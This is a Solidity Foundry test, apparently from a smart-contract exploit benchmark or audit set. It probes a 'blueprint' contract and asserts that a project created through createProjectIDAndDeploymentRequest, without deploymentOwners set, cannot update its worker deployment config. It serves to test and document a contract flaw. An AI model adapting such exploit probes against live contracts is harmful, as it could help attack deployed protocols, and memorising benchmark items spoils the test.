// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L03_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Setup payment token with zero costs
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        // Before probe: victim uses createAgentWithToken (sets deploymentOwners) and updates successfully
        bytes32 pid1 = bytes32(uint256(1));
        vm.prank(VICTIM);
        bytes32 req1 = blueprint.createAgentWithToken(
            pid1, "proposal1", dummyAddress, "url1", address(mockToken)
        );
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid1, req1);

        bytes memory data1 = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken), pid1, req1, "config1"
        );
        vm.prank(VICTIM);
        bool okBefore = _probe("updateConfig", address(blueprint), data1);
        assertTrue(okBefore, "before probe failed");

        // Attack: attacker creates via createProjectIDAndDeploymentRequest (deploymentOwners unset)
        bytes32 pid2 = bytes32(uint256(2));
        vm.prank(ATTACKER);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(pid2, "proposal2", "url2");
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid2, req2);

        // After probe: attacker attempts update, must revert due to missing deploymentOwners
        bytes memory data2 = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken), pid2, req2, "config2"
        );
        vm.prank(ATTACKER);
        bool okAfter = _probe("updateConfig", address(blueprint), data2);
        assertFalse(okAfter, "after probe should fail");
    }
}
